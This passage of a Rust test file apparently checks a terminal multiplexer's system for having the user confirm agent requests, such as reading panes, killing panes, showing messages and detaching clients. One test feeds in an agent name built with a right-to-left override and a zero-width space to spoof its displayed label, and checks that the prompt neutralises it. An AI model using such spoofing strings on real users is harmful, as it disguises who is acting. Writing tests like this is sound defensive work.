    let ways: [fn(&mut Scene); 2] = [|s| s.answer(PERSON, b"n"), |s| s.after(TIMEOUT)];
    let texts = [
        "pane.read denied: the user refused it",
        "pane.read denied: the user did not answer within [agents] confirm-timeout",
    ];
    for (deny, text) in ways.into_iter().zip(texts) {
        let mut s = Scene::asking_to_read_p0();
        deny(&mut s);
        assert_eq!(s.replies(AGENT), [denied(1, text)]);
        assert_eq!(s.wire.answers_settled(AGENT), 1, "{text}");
        s.assert_no_prompt();
    }
}

#[test]
fn a_read_whose_agent_left_answers_nothing() {
    let mut s = Scene::asking_to_read_p0();
    let client = ClientId(AGENT);
    s.wire.state.handle(StateMsg::ClientGone { client });
    assert_eq!(s.replies(AGENT), []);
    assert_eq!(s.wire.answers_settled(AGENT), 0);
    s.assert_no_prompt();
}

#[test]
fn the_agent_label_is_marked_and_comes_last() {
    let mut s = Scene::requesting_kill();
    let name = "evil\u{202e}gnp.\u{200b}flummux";
    s.wire.request(SECOND_AGENT, hello(Some(0), Some(name)));
    s.send(SECOND_AGENT, 1, kill(0));
    let prompts = s.prompts(PERSON);
    let [prompt] = prompts.as_slice() else {
        panic!("one prompt: {prompts:?}");
    };
    let last = prompt.lines().last().expect("a body has lines");
    assert_eq!(last, "Asked by agent 1 evil\u{FFFD}gnp.\u{FFFD}flummux");
    assert!(!prompt.contains(['\u{202e}', '\u{200b}']), "{prompt:?}");
    s.answer(PERSON, b"n");
    assert_eq!(s.replies(SECOND_AGENT), [denied(1, REFUSED)]);
    assert!(s.alive(0), "%0 alive");
    s.assert_no_prompt();
}

/// The scene under `request`, with [`OTHER`] attached to `w` beside
/// [`PERSON`], who touched it last and so is asked, and messages shown as a
/// line.
fn with_two_clients(request: &str) -> Scene {
    let mut s = Scene::configured(&format!(
        "[options.message]\ntype = \"line\"\n[agents]\n{request}\n"
    ));
    s.wire.request(OTHER, attach_session("w", BIG));
    s.wire.state.render_dirty();
    s.wire.queued(OTHER);
    s.input(PERSON, b"x");
    s.typed();
    s
}

/// Whether any frame sent to client `n` since the last look draws `text` on
/// the bottom row of [`BIG`].
fn shows(s: &mut Scene, n: u64, text: &str) -> bool {
    s.wire.state.render_dirty();
    s.wire.queued(n).into_iter().any(|msg| match msg {
        ServerMessage::Frame(update) => {
            let row: Option<String> = (0..BIG.cols)
                .map(|col| cell_at(&update, BIG.rows - 1, col).map(|cell| cell.ch))
                .collect();
            row.is_some_and(|row| row.contains(text))
        }
        _ => false,
    })
}

#[test]
fn display_message_under_request_asks_once_for_every_client() {
    let request = "request = [\"client.message\"]";
    for yes in [true, false] {
        let mut s = with_two_clients(request);
        s.send(AGENT, 1, say_hi());
        assert_eq!(
            s.prompts(PERSON),
            [body("display-message: \"hi\"", 0)],
            "one box"
        );
        assert_eq!(s.prompts(OTHER), [] as [String; 0], "only one client asked");
        s.answer(PERSON, if yes { b"y" } else { b"n" });
        let reply = if yes {
            done(1)
        } else {
            denied(1, "client.message denied: the user refused it")
        };
        assert_eq!(s.replies(AGENT), [reply]);
        assert_eq!(shows(&mut s, PERSON, "hi"), yes, "client 1");
        assert_eq!(shows(&mut s, OTHER, "hi"), yes, "client 3");
    }
}

#[test]
fn a_confirmed_message_is_asked_about_and_shown_with_its_overrides() {
    let mut s = with_two_clients("request = [\"client.message\"]");
    let message = AgentRequest::DisplayMessage {
        session: Some(0),
        text: "hi".into(),
        kind: Some(MessageKind::Box),
        position: Some(MessagePosition::Top),
        display_time_ms: Some(5000),
    };
    s.send(AGENT, 1, message);
    let line = "display-message -T box -P top -d 5000: \"hi\"";
    assert_eq!(s.prompts(PERSON), [body(line, 0)]);
    s.answer(PERSON, b"y");
    assert_eq!(s.replies(AGENT), [done(1)]);
    let top = Rect {
        col: 25,
        row: 0,
        cols: 29,
        rows: 3,
    };
    let clients = [PERSON, OTHER].map(ClientId);
    for client in clients {
        assert_eq!(s.wire.state.notices_on(client), ["hi"]);
        assert_eq!(s.wire.state.notice_places(client), [top]);
    }
    s.after(Duration::from_millis(4999));
    for client in clients {
        assert_eq!(s.wire.state.notices_on(client), ["hi"], "just before");
    }
    s.after(Duration::from_millis(1));
    for client in clients {
        assert_eq!(s.wire.state.notices_on(client), [""; 0], "its time is up");
    }
}

/// Asserts that agent 0's request 1 was answered `Done` and that both
/// clients of [`with_two_clients`] were told they detached on request.
fn assert_detached_both(s: &mut Scene) {
    assert_eq!(s.replies(AGENT), [done(1)]);
    s.wire.assert_detached_from("w", &[PERSON, OTHER]);
}

#[test]
fn detach_client_under_request_lists_every_client_and_detaches_them_after_y() {
    let mut s = with_two_clients("request = [\"client.detach\"]");
    s.send(AGENT, 1, AgentRequest::DetachClient { session: Some(0) });
    let action = "detach-client client 1\ndetach-client client 3";
    assert_eq!(s.prompts(PERSON), [body(action, 0)]);
    s.answer(PERSON, b"y");
    assert_detached_both(&mut s);
}
